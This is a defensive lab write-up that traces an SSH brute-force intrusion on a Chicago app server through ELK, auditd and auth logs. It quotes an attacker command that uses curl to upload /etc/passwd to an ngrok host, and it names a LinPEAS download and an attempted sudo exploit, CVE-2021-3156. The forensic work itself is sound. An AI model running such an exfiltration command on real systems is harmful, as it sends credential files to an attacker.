## Scenario

Dwight works as a web developer at Mountain Top Solutions in Chicago. He reported unusual activity originating from the private `10.x.x.x` network in the application development server logs. Dwight also stated that the server should only be accessed directly from the console or from his laptop through SSH on the `192.168.1.0/24` network.
  
You are provided with the following logs, already ingested into an ELK deployment:  
1. `apache2` access and error logs  
2. `auditd` logs, using rules from: 
`https://github.com/bfuzzy/auditd-attack/blob/master/auditd-attack.rules`
3. `auth.log`  
4. `syslog`

## Investigation Questions

1. What was the hostname of the compromised server? 
2. Which service and destination port did the attacker use to access the server?
3. Which password-cracking tool did the attacker likely use?
4. What was the first command executed by the attacker?
5. What was the first domain the attacker connected to from the server, and what file did the attacker download?
6. The attacker identified the version of a binary and attempted to exploit it. What was the utility, and which vulnerability did the attacker attempt to exploit?
7. The exploit did not work. The attacker then downloaded a script from a remote server to perform a different action. What was the remote server’s domain name, and what file did the attacker download?
8. The attacker executed the downloaded script. What URL did the script connect to?
9. Which local files were transferred during the malicious activity?
10. How many files were deleted during the attacker’s cleanup activity?

## Key Findings

| Finding                                     | Result                                 |
| ------------------------------------------- | -------------------------------------- |
| Compromised server                          | `APPSERV-Chicago`                      |
| Service and destination port                | SSH (`TCP/44322`)                      |
| Password-cracking tool                      | Hydra                                  |
| First command executed                      | `ls`                                   |
| First remote domain                         | `raw.githubusercontent.com`            |
| Downloaded file                             | `linpeas.sh`                           |
| Utility and attempted vulnerability         | `sudo`<br>`CVE-2021-3156`              |
| Second remote domain                        | `134430fcb321.ngrok.io`                |
| Downloaded script                           | `upload_btlo.sh`                       |
| Script callback/upload URL                  | `https://134430fcb321.ngrok.io/upload` |
| Files transferred during malicious activity | `/etc/passwd`<br>`/tmp/btlo.zip`       |
| Files deleted                               | 4 files                                |

## Investigation

### Lab setup and host identification

On the desktop, I found a README file explaining how to launch Kibana.

![Figure 1: Tools and files provided in the lab environment.](Images/01-Files-and-tools.png.png)
*Figure 1: Tools and files provided in the lab environment.*

After launching Kibana, I opened the Discover page and adjusted the time range to include the logs provided with the lab.

![Figure 2: Time range adjusted to display the lab’s log data.](Images/02-Date-range.png.png)
*Figure 2: Time range adjusted to display the lab’s log data.*

The first question asked for the hostname of the compromised server. Reviewing the authentication logs showed `APPSERV-Chicago` as the host associated with the activity. The same logs also contained both successful and failed authentication attempts.

![Figure 3: Authentication logs showing the hostname APPSERV-Chicago.](Images/03-Authentication-log-hostname.png.png)
*Figure 3: Authentication logs showing the hostname `APPSERV-Chicago`.*

### Identifying the attacker and initial access

I began by separating expected access from suspicious activity. Dwight’s laptop was expected to connect from the `192.168.1.0/24` network, while the reported anomalous traffic originated from the `10.x.x.x` range. Filtering the authentication logs with `message: "failed password"` returned 71 failed login events. These events showed repeated SSH authentication attempts from the suspicious source IP address `10.0.2.5`, using multiple ephemeral source ports.

![Figure 4: Failed SSH authentication attempts originating from 10.0.2.5.](Images/04-Failed-SSH-attempts.png.png)
*Figure 4: Failed SSH authentication attempts originating from `10.0.2.5`.*

Using the identified source IP address, I added a second filter for `accepted` and found two successful authentication events.

![Figure 5: Successful SSH authentication events associated with 10.0.2.5.](Images/05-Successful-SSH-authentication.png.png)
*Figure 5: Successful SSH authentication events associated with `10.0.2.5`.*

I then filtered the authentication logs using the successful `sshd` process ID, `21204`. This revealed the full SSH session from `10.0.2.5` to the application server at `10.0.2.13`. The logs showed that the attacker authenticated as the `vagrant` user and connected to the server’s SSH service on the nonstandard destination port `44322`. 

![Figure 6: SSH session associated with process ID 21204.](Images/06-SSH-session-PID-21204.png.png)
*Figure 6: SSH session associated with process ID `21204`, showing the compromised `vagrant` account and destination port `44322`.*

To identify the password-cracking tool, I filtered the authentication logs by user agent. The resulting events contained references to `Hydra`, indicating that the attacker used the Hydra login-cracking tool during the SSH password attack.

![Figure 7: User-agent filtering revealing Hydra activity.](Images/07-Hydra-user-agent.png.png)
*Figure 7: User-agent filtering revealing Hydra activity associated with the SSH password attack.*

### Tracing attacker commands and the first download

After identifying the successful SSH session, I filtered the authentication logs using the associated `sshd` process ID, `21204`. This showed that the session created child process PID `21459`. I then pivoted to the `auditd` logs, where PID `21459` was associated with a Bash shell running as PID `21460`. Filtering for processes launched by PID `21460` and reviewing them chronologically showed that the attacker’s first command was `ls`.

![Figure 8: Process chain linking the SSH session to Bash PID 21460.](Images/08-SSH-process-chain.png.png)
*Figure 8: Process chain linking the successful SSH session to Bash shell PID `21460`.*

![Figure 9: Commands launched from Bash PID 21460.](Images/09-Bash-PID-21460-commands.png.png)
*Figure 9: Commands launched from Bash PID `21460`, showing `ls` as the attacker’s first command.*

I continued tracing commands launched from the attacker’s Bash shell, PID `21460`, and identified a child process running `wget` as PID `23339`. This showed that the attacker used `wget` to retrieve a remote file. I then pivoted to audit event ID `46061`, which grouped the records for that execution and revealed the full download command. The URL showed that the attacker connected to `raw.githubusercontent.com` and downloaded `linpeas.sh`.

```
https://raw.githubusercontent.com/carlospolop/privilege-escalation-awesome-scripts-suite/master/linPEAS/linpeas.sh
```

![Figure 10: Bash PID 21460 launching wget as child process PID 23339.](Images/10-First-wget-process.png.png)
*Figure 10: Bash PID `21460` launching `wget` as child process PID `23339`.*

![Figure 11: Audit event 46061 revealing the LinPEAS download URL.](Images/11-LinPEAS-download-URL.png.png)
*Figure 11: Audit event `46061` revealing the full URL used to download `linpeas.sh` from `raw.githubusercontent.com`.*

Based on this evidence, the first domain contacted was `raw.githubusercontent.com`, and the downloaded file was `linpeas.sh`.

### Identifying the attempted privilege-escalation exploit

Continuing through the attacker’s shell timeline, I found the command `sudo --version`, indicating that the attacker was checking the installed `sudo` version. Audit event `75043` confirmed the command. Shortly afterward, an `EXECVE` record showed `python3 49521.py`, identifying the attempted exploit as `CVE-2021-3156`, also known as Baron Samedit.

![Figure 12: Bash PID 21460 launching sudo.](Images/12-Sudo-process.png.png)
*Figure 12: Bash PID `21460` launching the `sudo` utility.*

![Figure 13: Audit event 75043 confirming sudo --version.](Images/13-Sudo-version-check.png.png)
*Figure 13: Audit event `75043` confirming the `sudo --version` command.*

![Figure 14: Python 3 executing the CVE-2021-3156 exploit script.](Images/14-CVE-2021-3156-exploit.png.png)
*Figure 14: The attacker executing `49521.py` with Python 3 in an attempt to exploit CVE-2021-3156.*

### Downloading and executing the second script

I continued reviewing commands launched from Bash PID `21460` and identified the next `wget` execution at `10:16:49`. I then pivoted to audit event ID `75114`, where the related `EXECVE` record revealed the full command. The attacker downloaded `upload_btlo.sh` from `134430fcb321.ngrok.io`.

![Figure 15: Bash PID 21460 launching the second wget process.](Images/15-Second-wget-process.png.png)
*Figure 15: Bash PID `21460` launching the second `wget` process at `10:16:49`.*

![Figure 16: Audit event 75114 revealing the upload script download URL.](Images/16-Upload-script-download-URL.png.png)
*Figure 16: Audit event `75114` revealing the download of `upload_btlo.sh` from `134430fcb321.ngrok.io`.*

After identifying the downloaded script, I traced the next Bash execution under PID `21460`. Audit event `75123` showed the attacker running `chmod +x upload_btlo.sh`, making the script executable. A subsequent event referenced `./upload_btlo.sh` and created Bash PID `10921`. Filtering for activity associated with PID `10921` revealed two child `curl` processes. I then pivoted to audit event `75137`, which exposed the full command used to upload `/etc/passwd` to `https://134430fcb321.ngrok.io/upload`.

```
chmod +x upload_btlo.sh
```

![Figure 17: Audit event 75123 making upload_btlo.sh executable.](Images/17-Upload-script-chmod.png.png)
*Figure 17: Audit event `75123` showing `chmod +x upload_btlo.sh`.*

Audit event `75136` then showed a `PATH` record referencing:

```
./upload_btlo.sh
```

![Figure 18: Audit event 75136 linking upload_btlo.sh to Bash PID 10921.](Images/18-Upload-script-Bash-process.png.png)
*Figure 18: Audit event `75136` linking `./upload_btlo.sh` to Bash process PID `10921`.*

![Figure 19: Bash PID 10921 launching curl child processes.](Images/19-Curl-child-processes.png.png)
*Figure 19: Filtering on PID `10921` revealed child `curl` processes launched by the downloaded script.*

![Figure 20: Audit event 75137 revealing the passwd upload command.](Images/20-Passwd-upload-command.png.png)
*Figure 20: Audit event `75137` revealing the `curl` command used to upload `/etc/passwd` to the remote endpoint.*

Audit event `75137` revealed:

```
curl -F upload=@/etc/passwd https://134430fcb321.ngrok.io/upload
```

This showed that the script connected to:

```
https://134430fcb321.ngrok.io/upload
```

and attempted to upload `/etc/passwd`.

### Identifying transferred files and cleanup activity

The `curl` command showed that `/etc/passwd` was transferred from the compromised server to the attacker-controlled upload endpoint. Additional activity showed that `btlo.zip` was stored locally at `/tmp/btlo.zip`. These two paths answered the question regarding files transferred during the malicious activity.

To identify the attacker’s cleanup activity, I filtered for `rm` executions associated with Bash PID `21460`. The resulting command removed four files in a single execution: `49521.py`, `btlo.zip`, `fakepasswd`, and `linpeas.sh`.

![Figure 21: Audit event 75210 showing deletion of four files.](Images/21-File-deletion-command.png.png)
*Figure 21: Audit event `75210` showing a single `rm` command used to delete four files.*

## Conclusion

The investigation showed that the attacker likely used Hydra to gain SSH access to `APPSERV-Chicago` through TCP port `44322` using the `vagrant` account. After gaining access, the attacker downloaded `linpeas.sh`, attempted to exploit `sudo` through `CVE-2021-3156`, and then downloaded and executed `upload_btlo.sh`. The script attempted to upload `/etc/passwd` to an attacker-controlled endpoint. The attacker later attempted to remove evidence by deleting four files.

## Lessons Learned

The most difficult part of this investigation was keeping track of the relationships between SSH process IDs, Bash processes, child processes, and audit event IDs. I initially found it challenging to determine which value should be used as the next pivot and how individual audit records connected to a complete command. Following the parent and child process relationships eventually allowed me to reconstruct the attacker’s activity in chronological order.

I also learned that finding the correct answer is only part of an investigation. Each conclusion needs to be supported by clearly identified evidence. Organizing the screenshots and placing them beside the correct explanation was more difficult than expected, especially when several events contained similar process information.

Another challenge was accurately describing the movement of files. The activity included files downloaded to the server, a local file uploaded to a remote endpoint, and files deleted during cleanup. Separating those actions helped me avoid treating every file as though it had been transferred in the same direction.

For future investigations, I would maintain a running timeline containing timestamps, process IDs, parent process IDs, audit event IDs, commands, and related screenshots as I discover them. This would make the process chain easier to follow and reduce the amount of repeated searching and reorganization needed when writing the final report.
